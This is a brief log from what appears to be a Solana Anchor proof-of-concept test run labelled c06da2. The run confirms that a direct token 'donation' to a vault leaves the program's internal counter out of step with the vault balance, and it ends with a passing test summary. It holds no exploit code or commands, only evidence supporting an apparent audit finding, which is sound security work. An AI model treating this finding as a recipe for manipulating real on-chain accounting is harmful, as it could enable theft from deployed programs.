2026-12-09T16:17:30.447293Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: keeper executed market_transfer_in sig=aZdDsXA9rReug71LAgoe38RNorcVesXUWKmjfLtjDRPZWboovwwM9z6ojRRc4988WBmUS9Ph7ovsLeYk9px79jX amount=1000000
2026-12-09T16:17:30.449256Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: STATE label="after keeper market_transfer_in" internal_counter=101000000 vault_balance=102000000
2026-12-09T16:17:30.449309Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: c06da2 donation test confirmed: 1000000 SPL donation left internal counter at 100000000 (vault=101000000); only keeper market_transfer_in moved counter to 101000000.
ok

test result: ok. 3 passed; 0 failed; 0 ignored; 0 measured; 103 filtered out; finished in 64.42s

```
